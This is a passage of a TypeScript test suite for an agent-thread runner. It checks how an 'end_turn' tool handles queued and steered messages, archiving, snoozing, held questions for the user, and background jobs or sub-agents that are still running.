  s.result('completed', undefined, undefined, { answered: [firstId], answers: firstId, queuedTurns: 1 });
  s.text('m1', 'Sure, what is it?');
  s.result('completed', undefined, undefined, { answered: [secondId], answers: secondId, queuedTurns: 0 });
  await tick();
  const t = h.runner.get(thread.id);
  assert.equal(t.status, 'idle', 'the turn is over');
  assert.equal(t.archivedAt, undefined);
  assert.equal(t.needs, undefined, 'does not inherit the earlier needs: nothing');
  assert.equal(t.needsYou, true, 'notifies Mike about the queued answer');
});

test('queued CLI turn after an earlier end_turn does not inherit needs nothing, headline, or next', async () => {
  for (const steerBeforeEndTurn of [false, true]) {
    const h = makeHarness();
    const { thread, s } = start(h);
    const { call } = tools(h, thread.id, undefined, () => true);
    if (steerBeforeEndTurn) h.runner.send(thread.id, 'Also check the staging build');
    const first = { headline: 'First part done', needs: 'nothing', next: ['Old follow-up'] };
    toolCall(s, 'e1', END_TURN, first);
    const r = await call('end_turn', first);
    s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e1', ok: true, text: r.text, truncated: false, images: [] } });
    s.text('m1', 'First part finished.');
    if (!steerBeforeEndTurn) h.runner.send(thread.id, 'Also check the staging build');
    const [firstId, secondId] = s.sent.map((m) => m.id!);
    s.result('completed', undefined, undefined, { answered: [firstId], answers: firstId, queuedTurns: 1 });
    // Second CLI turn answers the queued message without calling end_turn.
    s.text('m2', 'Staging build failed on tests; should I fix it?');
    s.result('completed', undefined, undefined, { answered: [secondId], answers: secondId, queuedTurns: 0 });
    await tick();
    const t = h.runner.get(thread.id);
    assert.equal(t.status, 'idle');
    assert.equal(t.needs, undefined, `steerBeforeEndTurn=${steerBeforeEndTurn}: no inherited needs: nothing`);
    assert.equal(t.needsYou, true, `steerBeforeEndTurn=${steerBeforeEndTurn}: notifies Mike`);
    assert.equal(t.waitState, 'needsYou');
    const done = h.events(thread.id).filter((e) => e.type === 'turn.completed').at(-1) as { next?: string[] };
    assert.equal(done.next, undefined, 'no inherited follow-ups');
    assert.equal(t.preview, 'Staging build failed on tests; should I fix it?');
    const m1 = h.events(thread.id).find((e) => e.type === 'assistant.text' && e.itemId === 'm1');
    assert.equal(m1?.type === 'assistant.text' && m1.part, undefined, 'Part 1 text omits part');
    const m2 = h.events(thread.id).find((e) => e.type === 'assistant.text' && e.itemId === 'm2');
    assert.equal(m2?.type === 'assistant.text' && m2.final, undefined, 'queued turn text before end_turn is not marked final');
    assert.equal(m2?.type === 'assistant.text' && m2.part, 1, 'queued Part 2 text carries part: 1');
  }
});

test('a steered message folded into the same CLI turn after end_turn does not inherit needs nothing or archive', async () => {
  const h = makeHarness();
  const { thread, s } = start(h);
  const { call } = tools(h, thread.id, undefined, () => true);
  const first = { headline: 'Done', needs: 'nothing', archive: true, next: ['Old follow-up'] };
  toolCall(s, 'e1', END_TURN, first);
  const r = await call('end_turn', first);
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e1', ok: true, text: r.text, truncated: false, images: [] } });
  s.text('m1', 'Done with the first request.');
  h.runner.send(thread.id, 'Hold on, check auth too');
  // CLI folds the steered message into the same CLI turn; agent replies without calling end_turn again.
  s.text('m2', 'Found an auth bug; want me to patch it?');
  const [firstId, secondId] = s.sent.map((m) => m.id!);
  s.result('completed', undefined, undefined, { answered: [firstId, secondId], answers: secondId, queuedTurns: 0 });
  await tick();
  const t = h.runner.get(thread.id);
  assert.equal(t.status, 'idle');
  assert.equal(t.archivedAt, undefined);
  assert.equal(t.needs, undefined);
  assert.equal(t.needsYou, true);
  const done = h.events(thread.id).filter((e) => e.type === 'turn.completed').at(-1) as { next?: string[] };
  assert.equal(done.next, undefined);
  assert.equal(t.preview, 'Found an auth bug; want me to patch it?');
});

test('a steered message dropped by the CLI after end_turn notifies instead of inheriting needs nothing or archiving', async () => {
  const h = makeHarness();
  const { thread, s } = start(h);
  const { call } = tools(h, thread.id, undefined, () => true);
  h.runner.send(thread.id, "Wait, don't archive");
  const first = { headline: 'Done', needs: 'nothing', archive: true };
  toolCall(s, 'e1', END_TURN, first);
  const r = await call('end_turn', first);
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e1', ok: true, text: r.text, truncated: false, images: [] } });
  s.text('m1', 'All done.');
  const [firstId] = s.sent.map((m) => m.id!);
  // CLI finishes only the first message with queuedTurns: 0, dropping the second.
  s.result('completed', undefined, undefined, { answered: [firstId], answers: firstId, queuedTurns: 0 });
  await tick();
  const t = h.runner.get(thread.id);
  assert.equal(t.archivedAt, undefined, 'not archived when a steered message was dropped');
  assert.equal(t.needs, undefined);
  assert.equal(t.needsYou, true, 'notifies Mike that his message was dropped');
  assert.match(String(t.preview), /dropped by the CLI/, 'preview shows the drop note, not the stale Done headline');
  assert.ok(h.events(thread.id).some((e) => e.type === 'system.note' && /dropped by the CLI/.test(String(e.text))));
});

test('queued CLI turn after steer-before-end_turn can call end_turn cleanly without ALREADY_ENDED or ARCHIVE_ADDED', async () => {
  // Part 2 asks Mike (previously refused as ALREADY_ENDED because takenEndTurn saw Part 1's call after user.message).
  {
    const h = makeHarness();
    const { thread, s } = start(h);
    const { call } = tools(h, thread.id, undefined, () => true);
    h.runner.send(thread.id, 'Also check staging');
    const first = { headline: 'First part done', needs: 'nothing' };
    toolCall(s, 'e1', END_TURN, first);
    const r1 = await call('end_turn', first);
    s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e1', ok: !r1.error, text: r1.text, truncated: false, images: [] } });
    s.text('m1', 'First part done.');
    const [firstId, secondId] = s.sent.map((m) => m.id!);
    s.result('completed', undefined, undefined, { answered: [firstId], answers: firstId, queuedTurns: 1 });
    // Part 2 answers the queued message and calls end_turn with asks.
    const second = { headline: 'Deploy staging?', needs: 'you', asks: [{ question: 'Deploy staging now?', options: [{ label: 'Yes', does: 'I proceed' }, { label: 'No', does: 'I stop here' }] }] };
    toolCall(s, 'e2', END_TURN, second);
    const r2 = await call('end_turn', second);
    assert.equal(r2.error, false, r2.text);
    assert.match(r2.text, /^Noted: this thread will wait in Needs you/);
    s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e2', ok: true, text: r2.text, truncated: false, images: [] } });
    s.text('m2', 'Staging is ready to deploy.');
    s.result('completed', undefined, undefined, { answered: [secondId], answers: secondId, queuedTurns: 0 });
    await tick();
    const t = h.runner.get(thread.id);
    assert.equal(t.needs, 'you');
    assert.equal(t.needsYou, true);
    assert.deepEqual(t.asks?.map((a: { action: string }) => a.action), ['Deploy staging now?']);
    assert.equal(t.preview, 'Deploy staging?');
  }
  // Part 2 archives with headline/next (previously returned ARCHIVE_ADDED and dropped headline/next).
  {
    const h = makeHarness();
    const { thread, s } = start(h);
    const { call } = tools(h, thread.id, undefined, () => true);
    h.runner.send(thread.id, 'Archive once done');
    const first = { headline: 'First part done', needs: 'nothing' };
    toolCall(s, 'e1', END_TURN, first);
    const r1 = await call('end_turn', first);
    s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e1', ok: !r1.error, text: r1.text, truncated: false, images: [] } });
    s.text('m1', 'First part done.');
    const [firstId, secondId] = s.sent.map((m) => m.id!);
    s.result('completed', undefined, undefined, { answered: [firstId], answers: firstId, queuedTurns: 1 });
    const second = { headline: 'All archived', needs: 'nothing', archive: true, next: ['Check prod metrics later'] };
    toolCall(s, 'e2', END_TURN, second);
    const r2 = await call('end_turn', second);
    assert.equal(r2.error, false, r2.text);
    assert.match(r2.text, /^Noted: this thread is done/, 'taken as a fresh end_turn, not ARCHIVE_ADDED');
    s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e2', ok: true, text: r2.text, truncated: false, images: [] } });
    s.text('m2', 'Archived.');
    s.result('completed', undefined, undefined, { answered: [secondId], answers: secondId, queuedTurns: 0 });
    await tick();
    const t = h.runner.get(thread.id);
    assert.ok(t.archivedAt);
    assert.equal(t.preview, 'All archived');
    const done = h.events(thread.id).filter((e) => e.type === 'turn.completed').at(-1) as { next?: string[] };
    assert.deepEqual(done.next, ['Check prod metrics later']);
  }
});

test('a repeat end_turn with no new message: archive is added and the card stands, anything else is refused and changes nothing', async () => {
  const h = makeHarness();
  const { thread, s } = start(h);
  const { call } = tools(h, thread.id, undefined, () => true);
  const send = async (itemId: string, input: Record<string, unknown>) => {
    toolCall(s, itemId, END_TURN, input);
    const r = await call('end_turn', input);
    s.out({ kind: 'event', event: { type: 'tool.result', itemId, ok: !r.error, text: r.text, truncated: false, images: [] } });
    return r;
  };
  await send('e1', { headline: 'Fixed', needs: 'nothing', next: ['Do the next thing'] });
  s.text('m1', 'That is fixed.');
  // The refused one's card doesn't replace the one that was taken.
  const refused = await send('e2', { needs: 'you', asks: [{ question: 'Really?' }] });
  assert.equal(refused.error, true);
  assert.match(refused.text, /Already ended/);
  const added = await send('e3', { needs: 'nothing', archive: true });
  assert.equal(added.error, false);
  assert.match(added.text, /will be archived/);
  const n = h.events(thread.id).filter((e) => e.type === 'assistant.text').length;
  s.result('completed');
  await tick();
  const t = h.runner.get(thread.id);
  assert.ok(t.archivedAt);
  const done = h.events(thread.id).filter((e) => e.type === 'turn.completed').at(-1) as { needs?: string; next?: string[] };
  assert.equal(done.needs, 'nothing');
  assert.deepEqual(done.next, ['Do the next thing']);
  assert.equal(h.events(thread.id).filter((e) => e.type === 'assistant.text').length, n);
});

test('a repeat end_turn with no new message can add snooze, and the card stands', async () => {
  const h = makeHarness();
  const { thread, s } = start(h);
  const { call } = tools(h, thread.id, undefined, () => true);
  const send = async (itemId: string, input: Record<string, unknown>) => {
    toolCall(s, itemId, END_TURN, input);
    const r = await call('end_turn', input);
    s.out({ kind: 'event', event: { type: 'tool.result', itemId, ok: !r.error, text: r.text, truncated: false, images: [] } });
    return r;
  };
  await send('e1', { headline: 'Ordered', needs: 'nothing', next: ['Check the parts fit'] });
  s.text('m1', 'Ordered the parts.');
  const added = await send('e2', { headline: 'Hibernating', needs: 'nothing', snooze: '1d' });
  assert.equal(added.error, false);
  assert.match(added.text, /will hibernate/);
  s.result('completed');
  await tick();
  const t = h.runner.get(thread.id);
  assert.equal(t.snoozedUntil, new Date(h.clock.now() + 86_400_000).toISOString());
  const done = h.events(thread.id).filter((e) => e.type === 'turn.completed').at(-1) as { next?: string[] };
  assert.deepEqual(done.next, ['Check the parts fit']);
});

test('end_turn refuses snooze "off" and over-long words, in both forms, so the agent can say it again', async () => {
  for (const oneReply of [true, false]) {
    const h = makeHarness();
    const { thread, s } = start(h);
    s.text('m1', 'Done.');
    const { call } = tools(h, thread.id, undefined, () => oneReply);
    const off = await call('end_turn', { needs: 'nothing', summary: ['Done.'], snooze: 'off' });
    assert.equal(off.error, true);
    assert.match(off.text, /^Not ended: snooze takes when/);
    const long = await call('end_turn', { needs: 'nothing', summary: ['Done.'], snooze: 'x'.repeat(301) });
    assert.equal(long.error, true);
    const fine = await call('end_turn', { needs: 'nothing', summary: ['Done.'], snooze: 'when the phone arrives' });
    assert.equal(fine.error, false, fine.text);
    if (!oneReply) assert.match(fine.text, /will be hibernated once the turn is over/);
  }
});

test('a repeat end_turn cannot archive a turn that is waiting on Alex', async () => {
  const h = makeHarness();
  const { thread, s } = start(h);
  const { call } = tools(h, thread.id, undefined, () => true);
  const asks = { needs: 'you', asks: [{ question: 'Deploy it?', options: [{ label: 'Deploy', does: 'Publish' }, { label: 'Wait', does: 'Leave it' }] }] };
  toolCall(s, 'e1', END_TURN, asks);
  const r = await call('end_turn', asks);
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e1', ok: true, text: r.text, truncated: false, images: [] } });
  const again = { needs: 'nothing', archive: true };
  toolCall(s, 'e2', END_TURN, again);
  const refused = await call('end_turn', again);
  assert.equal(refused.error, true);
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e2', ok: false, text: refused.text, truncated: false, images: [] } });
  s.result('completed');
  await tick();
  assert.equal(h.runner.get(thread.id).archivedAt, undefined);
  assert.equal(h.runner.get(thread.id).needs, 'you');
});

test("Codex's summary is the reply, and its final answer after it doesn't take over the preview", async () => {
  const h = makeHarness();
  const { thread, s } = start(h);
  const t = buildThreadbearTools(h.runner, thread.id, Date.now, undefined, undefined, undefined, { plainCardNote: false, provider: 'codex' }).find((x) => x.name === 'end_turn')!;
  toolCall(s, 'e1', END_TURN, { summary: ['Fixed it.'] });
  const r = (await t.handler({ summary: ['Fixed it.'] } as never, {})) as { content: { text: string }[]; isError?: boolean };
  assert.equal(r.isError, undefined);
  assert.match(r.content[0].text, /one short line/);
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e1', ok: true, text: r.content[0].text, truncated: false, images: [] } });
  s.text('m1', 'Done.');
  const texts = h.events(thread.id).filter((e) => e.type === 'assistant.text');
  assert.deepEqual(texts.map((e) => e.type === 'assistant.text' && e.text), ['- Fixed it.', 'Done.']);
  assert.equal(h.runner.get(thread.id).preview, '- Fixed it.');
});

// Thread 66935d23, 29 Oct 2026: a walkthrough written in a narration block
// reached Mike as the API's one-paragraph summary of it, and the agent's
// rewrite after end_turn was dropped as a repeat.
test('a reply that came only as a summary: end_turn asks for it again, and the rewrite takes its place', async () => {
  const h = makeHarness();
  const { thread, s } = start(h);
  const { call } = tools(h, thread.id);
  const summary = "I've resent the full step-by-step setup instructions.";
  s.out({ kind: 'event', event: { type: 'assistant.text', itemId: 'm1:1', text: summary, narration: true } });
  toolCall(s, 'e1', END_TURN, { needs: 'you' });
  const r = await call('end_turn', { needs: 'you', asks: [{ action: 'Do step 1', why: 'It comes first.' }] });
  assert.equal(r.error, false, 'a summary is still a reply: no refusal loop');
  assert.match(r.text, /^Noted: this thread will wait in Needs you/);
  assert.match(r.text, /only a short summary of your last message/);
  assert.match(r.text, /Write the whole message again now, as ordinary text with nothing after it/);
  assert.doesNotMatch(r.text, /Stop here/);
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e1', ok: true, text: r.text, truncated: false, images: [] } });
  // The rewrite, streamed then whole: kept, under the summary's itemId.
  s.out({ kind: 'delta', delta: { type: 'assistant.text.delta', itemId: 'm2:0', text: '**Step 1' } });
  s.text('m2:0', '**Step 1:** open the Claude app.\n\n**Step 2:** paste the prompt.');
  // Anything after that is a repeat again.
  s.text('m3:0', 'Over to you.');
  const texts = h.events(thread.id).filter((e) => e.type === 'assistant.text');
  assert.deepEqual(
    texts.map((e) => [e.itemId, e.text, e.type === 'assistant.text' && e.narration]),
    [
      ['m1:1', summary, true],
      ['m1:1', '**Step 1:** open the Claude app.\n\n**Step 2:** paste the prompt.', undefined],
    ],
  );
  assert.equal(h.runner.get(thread.id).preview, '**Step 1:** open the Claude app. **Step 2:** paste the prompt.');
  s.result('completed');
  // An agent reading the thread gets the reply, not the summary as well.
  const read = await call('read_thread', { threadId: thread.id });
  assert.match(read.text, /Step 2/);
  assert.doesNotMatch(read.text, /resent the full/);
});

test('end_turn asks once whether asks wait for a shell job still running, and the thread stays under Running when they do', async () => {
  // 24 Nov 2026: "it's landing now, I'll confirm here once it's on main",
  // with an ask about a PR, sat in Mike's Inbox while the landing ran.
  const ask = { asks: [{ question: 'Pass on the Terminal tabs PR?', options: [{ label: 'Pass', does: 'I leave the PR alone' }, { label: 'Take it', does: 'I work on the PR' }] }] };
  const h = makeHarness();
  const { thread, s } = start(h);
  s.text('m1', 'Landing now.');
  s.out({ kind: 'tasks', tasks: [{ id: 'b1', type: 'local_bash', kind: 'shell', description: 'Land the picker fix' }] });
  const { call } = tools(h, thread.id, undefined, () => true);
  toolCall(s, 'e1', END_TURN, ask);
  const refused = await call('end_turn', ask);
  assert.equal(refused.error, true);
  assert.match(refused.text, /^Not ended: you are asking the user something while a background job of yours is still running \("Land the picker fix"\)/);
  assert.match(refused.text, /askWhen: "jobsEnd"/);
  assert.match(refused.text, /askWhen: "now"/);
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e1', ok: false, text: refused.text, truncated: false, images: [] } });
  // Said: taken, and the thread isn't waiting on Mike while the job runs.
  const held = { ...ask, askWhen: 'jobsEnd' };
  toolCall(s, 'e2', END_TURN, held);
  assert.equal((await call('end_turn', held)).error, false);
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e2', ok: true, text: 'Noted: this thread needs the user.', truncated: false, images: [] } });
  s.result('completed');
  let sum = h.runner.get(thread.id);
  assert.equal(sum.needs, 'you');
  assert.equal(sum.asksAfterJobs, true);
  assert.equal(sum.needsYou, false);
  assert.equal(sum.waitState, 'job');
  // The job ends and no turn comes to read it: the asks are Mike's.
  s.out({ kind: 'tasks', tasks: [] });
  h.clock.advance(60_000);
  sum = h.runner.get(thread.id);
  assert.equal(sum.waitState, 'needsYou');
});

test('end_turn that would put the thread away refuses once while its own sub-agents run, then takes the repeat', async () => {
  // 1 Dec 2026: three background sub-agents, then snooze "6h": the CLI went
  // as the turn ended and took all three with it.
  const h = makeHarness();
  const { thread, s } = start(h);
  s.text('m1', 'Three fixes are underway.');
  s.out({ kind: 'tasks', tasks: [{ id: 'a1', type: 'local_agent', kind: 'agent', description: 'Fix the picker' }, { id: 'a2', type: 'local_agent', kind: 'agent', description: 'Fix the dock' }] });
  const { call } = tools(h, thread.id, undefined, () => true);
  const away = { needs: 'nothing', snooze: '6h' };
  toolCall(s, 'e1', END_TURN, away);
  const refused = await call('end_turn', away);
  assert.equal(refused.error, true);
  assert.match(refused.text, /^Not ended: putting this thread away would stop your background work still running \("Fix the picker", "Fix the dock"\): with snooze /);
  assert.match(refused.text, /schedule_message/);
  assert.match(refused.text, /call end_turn again the same way/);
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e1', ok: false, text: refused.text, truncated: false, images: [] } });
  // Meant: the same call again is taken, and the thread goes away.
  toolCall(s, 'e2', END_TURN, away);
  const taken = await call('end_turn', away);
  assert.equal(taken.error, false, taken.text);
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e2', ok: true, text: taken.text, truncated: false, images: [] } });
  s.result('completed');
  await tick();
  assert.ok(h.runner.get(thread.id).snoozedUntil);
});

test('end_turn archiving with a shell job running names it, with no work it puts the thread away at once, and a card for the user is never held up', async () => {
  const h = makeHarness();
  const { thread, s } = start(h);
  s.text('m1', 'Landing now.');
  s.out({ kind: 'tasks', tasks: [{ id: 'b1', type: 'local_bash', kind: 'shell', description: 'Land the picker fix' }] });
  const { call } = tools(h, thread.id, undefined, () => true);
  const archive = { needs: 'nothing', archive: true };
  toolCall(s, 'e1', END_TURN, archive);
  const refused = await call('end_turn', archive);
  assert.equal(refused.error, true);
  assert.match(refused.text, /^Not ended: putting this thread away would stop your background work still running \("Land the picker fix"\): with archive /);
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e1', ok: false, text: refused.text, truncated: false, images: [] } });
  s.out({ kind: 'tasks', tasks: [] });
  s.result('completed');
  await tick();
  // No work running: snooze is taken at once.
  h.runner.send(thread.id, 'next');
  await tick();
  const s2 = h.adapter.last;
  s2.text('m2', 'Done.');
  const snooze = { needs: 'nothing', snooze: '6h' };
  toolCall(s2, 'e2', END_TURN, snooze);
  const taken = await call('end_turn', snooze);
  assert.equal(taken.error, false, taken.text);
  s2.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e2', ok: true, text: taken.text, truncated: false, images: [] } });
  s2.result('completed');
  await tick();
  // needs "you" with a sub-agent running: snooze means nothing there.
  h.runner.send(thread.id, 'and now?');
  await tick();
  const s3 = h.adapter.last;
  s3.text('m3', 'Over to you.');
  s3.out({ kind: 'tasks', tasks: [{ id: 'a1', type: 'local_agent', kind: 'agent', description: 'Fix the picker' }] });
  const ask = { needs: 'you', snooze: '6h', asks: [{ question: 'Ship the picker fix?', options: [{ label: 'Ship it', does: 'I release the fix' }, { label: 'Hold', does: 'I keep it local' }] }] };
  toolCall(s3, 'e3', END_TURN, ask);
  const r = await call('end_turn', ask);
  assert.equal(r.error, false, r.text);
});

test('end_turn adding snooze after one was taken is caught as well, and not once the taken one waits on the user', async () => {
  const h = makeHarness();
  const { thread, s } = start(h);
  s.text('m1', 'Fixes are underway.');
  s.out({ kind: 'tasks', tasks: [{ id: 'a1', type: 'local_agent', kind: 'agent', description: 'Fix the picker' }] });
  const { call } = tools(h, thread.id, undefined, () => true);
  toolCall(s, 'e1', END_TURN, { needs: 'nothing' });
  const first = await call('end_turn', { needs: 'nothing' });
  assert.equal(first.error, false, first.text);
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e1', ok: true, text: first.text, truncated: false, images: [] } });
  // needs left out with asks would read as "you", but a repeat only adds the snooze.
  const add = { snooze: '6h', asks: [{ question: 'Ship it?' }] };
  toolCall(s, 'e2', END_TURN, add);
  const refused = await call('end_turn', add);
  assert.equal(refused.error, true);
  assert.match(refused.text, /^Not ended: putting this thread away would stop your background work still running \("Fix the picker"\): with snooze /);
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e2', ok: false, text: refused.text, truncated: false, images: [] } });
  s.result('completed');
  await tick();
  // A turn that ended on the user: a later snooze is just a repeat.
  h.runner.send(thread.id, 'next');
  await tick();
  const s2 = h.adapter.last;
  s2.text('m2', 'Over to you.');
  s2.out({ kind: 'tasks', tasks: [{ id: 'a2', type: 'local_agent', kind: 'agent', description: 'Fix the dock' }] });
  const ask = { needs: 'you', asks: [{ question: 'Ship the dock fix?', options: [{ label: 'Ship it', does: 'I release the fix' }, { label: 'Hold', does: 'I keep it local' }] }] };
  toolCall(s2, 'e3', END_TURN, ask);
  const asked = await call('end_turn', ask);
  assert.equal(asked.error, false, asked.text);
  s2.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e3', ok: true, text: asked.text, truncated: false, images: [] } });
  toolCall(s2, 'e4', END_TURN, { needs: 'nothing', snooze: '6h' });
  const repeat = await call('end_turn', { needs: 'nothing', snooze: '6h' });
  assert.doesNotMatch(repeat.text, /putting this thread away/);
});

test("end_turn snoozing: a sub-agent the thread's record has running is named", async () => {
  const h = makeHarness();
  const { thread, s } = start(h);
  s.text('m1', 'Nothing running.');
  const { call } = tools(h, thread.id, undefined, () => true);
  const away = { needs: 'nothing', snooze: '1h' };
  toolCall(s, 'e1', END_TURN, away);
  const taken = await call('end_turn', away);
  assert.equal(taken.error, false, taken.text);
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e1', ok: true, text: taken.text, truncated: false, images: [] } });
  s.result('completed');
  await tick();
  h.runner.send(thread.id, 'next');
  await tick();
  const s2 = h.adapter.last;
  s2.text('m2', 'One more.');
  h.runner.updateSubagent(h.runner.threads.get(thread.id)!, { id: 'x1', description: 'Audit the dock', status: 'running', background: true });
  toolCall(s2, 'e2', END_TURN, away);
  const refused = await call('end_turn', away);
  assert.equal(refused.error, true);
  assert.match(refused.text, /\("Audit the dock"\)/);
});

test('an agent that stops after the refusal leaves the thread out, with its work still going', async () => {
  // The Stop hook doesn't send a turn back while background work runs, so
  // the refused call is the turn's card: without the snooze (Gemini's review).
  const h = makeHarness();
  const { thread, s } = start(h);
  s.text('m1', 'Fixes are underway.');
  s.out({ kind: 'tasks', tasks: [{ id: 'a1', type: 'local_agent', kind: 'agent', description: 'Fix the picker' }] });
  const { call } = tools(h, thread.id, undefined, () => true);
  const away = { needs: 'nothing', snooze: '6h' };
  toolCall(s, 'e1', END_TURN, away);
  const refused = await call('end_turn', away);
  assert.equal(refused.error, true);
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e1', ok: false, text: refused.text, truncated: false, images: [] } });
  s.text('m2', "I'll let them finish.");
  s.result('completed');
  await tick();
  const sum = h.runner.get(thread.id);
  assert.equal(sum.snoozedUntil, undefined);
  assert.equal(sum.archivedAt, undefined);
  assert.equal(s.killed, false, 'the CLI and its sub-agent are still there');
});

test('a refusal after an accepted snooze takes that snooze back too', async () => {
  // Codex and Gemini's third review: the refused repeat restored the call
  // before it, snooze and all, and stopping there killed the new work.
  const h = makeHarness();
  const { thread, s } = start(h);
  s.text('m1', 'Done for now.');
  const { call } = tools(h, thread.id, undefined, () => true);
  const away = { needs: 'nothing', snooze: '6h' };
  toolCall(s, 'e1', END_TURN, away);
  const taken = await call('end_turn', away);
  assert.equal(taken.error, false, taken.text);
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e1', ok: true, text: taken.text, truncated: false, images: [] } });
  s.out({ kind: 'tasks', tasks: [{ id: 'a1', type: 'local_agent', kind: 'agent', description: 'Fix the picker' }] });
  toolCall(s, 'e2', END_TURN, away);
  const refused = await call('end_turn', away);
  assert.equal(refused.error, true);
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e2', ok: false, text: refused.text, truncated: false, images: [] } });
  s.result('completed');
  await tick();
  assert.equal(h.runner.get(thread.id).snoozedUntil, undefined);
  assert.equal(s.killed, false);
});

test('the older end_turn form refuses once to snooze with its own work running', async () => {
  const h = makeHarness();
  const { thread, s } = start(h);
  s.text('m1', 'Fixes are underway.');
  s.out({ kind: 'tasks', tasks: [{ id: 'a1', type: 'local_agent', kind: 'agent', description: 'Fix the picker' }] });
  const { call } = tools(h, thread.id);
  const away = { needs: 'nothing', snooze: '6h', summary: ['Started the fixes.'] };
  toolCall(s, 'e1', END_TURN, away);
  const refused = await call('end_turn', away);
  assert.equal(refused.error, true, refused.text);
  assert.match(refused.text, /^Not ended: putting this thread away would stop your background work still running \("Fix the picker"\)/);
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e1', ok: false, text: refused.text, truncated: false, images: [] } });
  toolCall(s, 'e2', END_TURN, away);
  assert.doesNotMatch((await call('end_turn', away)).text, /putting this thread away/);
});

test('held asks: the next turn is asked once before ending with nothing, and a job started later holds nothing', async () => {
  // Codex and Gemini's review, 24 Nov: the turn the landing's end opens
  // said "Landed", needs nothing, and the held card was gone unseen.
  const ask = { asks: [{ question: 'Pass on the Terminal tabs PR?', options: [{ label: 'Pass', does: 'I leave the PR alone' }, { label: 'Take it', does: 'I work on the PR' }] }], askWhen: 'jobsEnd' };
  const h = makeHarness();
  const { thread, s } = start(h);
  s.text('m1', 'Landing now.');
  s.out({ kind: 'tasks', tasks: [{ id: 'b1', type: 'local_bash', kind: 'shell', description: 'Land the picker fix' }] });
  const { call } = tools(h, thread.id, undefined, () => true);
  toolCall(s, 'e1', END_TURN, ask);
  assert.equal((await call('end_turn', ask)).error, false);
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e1', ok: true, text: 'Noted: this thread needs the user.', truncated: false, images: [] } });
  s.result('completed');
  assert.equal(h.runner.get(thread.id).waitState, 'job');
  // The landing goes and a dev server is left: it isn't what the asks wait for.
  s.out({ kind: 'tasks', tasks: [{ id: 'b2', type: 'local_bash', kind: 'shell', description: 'Dev server' }] });
  assert.equal(h.runner.get(thread.id).waitState, 'job', 'held through the wake grace');
  h.clock.advance(60_000);
  assert.equal(h.runner.get(thread.id).asksAfterJobs, undefined);
  assert.equal(h.runner.get(thread.id).waitState, 'needsYou');
  // A turn that ends with no end_turn at all leaves the held card standing.
  h.runner.send(thread.id, 'next');
  await tick();
  const s2 = h.adapter.last;
  s2.text('m2', 'Landed.');
  s2.result('completed');
  const sum = h.runner.get(thread.id);
  assert.equal(sum.needs, 'you');
  assert.equal(sum.asks?.[0].action, 'Pass on the Terminal tabs PR?');
  // And one can't end with nothing without hearing about them, once.
  h.runner.send(thread.id, 'and now?');
  await tick();
  const s3 = h.adapter.last;
  s3.text('m3', 'All landed.');
  const done = { needs: 'nothing' };
  toolCall(s3, 'e2', END_TURN, done);
  const refused = await call('end_turn', done);
  assert.equal(refused.error, true);
  assert.match(refused.text, /^Not ended: last turn you held asks back until your job ended, and the user has not seen them \("Pass on the Terminal tabs PR\?"\)/);
  s3.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e2', ok: false, text: refused.text, truncated: false, images: [] } });
  toolCall(s3, 'e3', END_TURN, done);
  assert.equal((await call('end_turn', done)).error, false);
});

test('end_turn with asks and a shell job running: "now" is taken at once and goes to the Inbox, and with no job nothing is asked', async () => {
  const ask = { asks: [{ question: 'Does the preview look right?', options: [{ label: 'Yes', does: 'I proceed' }, { label: 'No', does: 'I stop here' }] }] };
  const h = makeHarness();
  const { thread, s } = start(h);
  s.text('m1', 'The preview is up.');
  s.out({ kind: 'tasks', tasks: [{ id: 'b1', type: 'local_bash', kind: 'shell', description: 'Dev server' }] });
  const { call } = tools(h, thread.id, undefined, () => true);
  const now = { ...ask, askWhen: 'now' };
  toolCall(s, 'e1', END_TURN, now);
  assert.equal((await call('end_turn', now)).error, false);
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e1', ok: true, text: 'Noted: this thread needs the user.', truncated: false, images: [] } });
  s.result('completed');
  const sum = h.runner.get(thread.id);
  assert.equal(sum.asksAfterJobs, undefined);
  assert.equal(sum.waitState, 'needsYou');

  const other = makeHarness();
  const o = start(other);
  o.s.text('m1', 'Done.');
  const plain = tools(other, o.thread.id, undefined, () => true);
  toolCall(o.s, 'e1', END_TURN, ask);
  assert.equal((await plain.call('end_turn', ask)).error, false);
});

test('end_turn asks once about an ask pointing at another thread with no link, and takes a thread: link', async () => {
  // 17 Nov 2026: "Pick a direction ... in its own thread", no answers, no
  // link, and on the phone no way to that thread.
  const deadEnd = { asks: [{ question: 'Is it lit?', options: [{ label: 'Yes', does: 'I proceed' }, { label: 'No', does: 'I stop here' }] }, { question: 'Pick a direction for the app in its own thread.' }] };
  const h = makeHarness();
  const { thread, s } = start(h);
  s.text('m1', 'Checked the lights.');
  const { call } = tools(h, thread.id, undefined, () => true);
  toolCall(s, 'e1', END_TURN, deadEnd);
  const refused = await call('end_turn', deadEnd);
  assert.equal(refused.error, true);
  assert.match(refused.text, /^Not ended: an ask on this card points at another thread/);
  assert.match(refused.text, /Pick a direction/);
  assert.doesNotMatch(refused.text, /Is it lit/);
  assert.match(refused.text, /thread:<its id/);
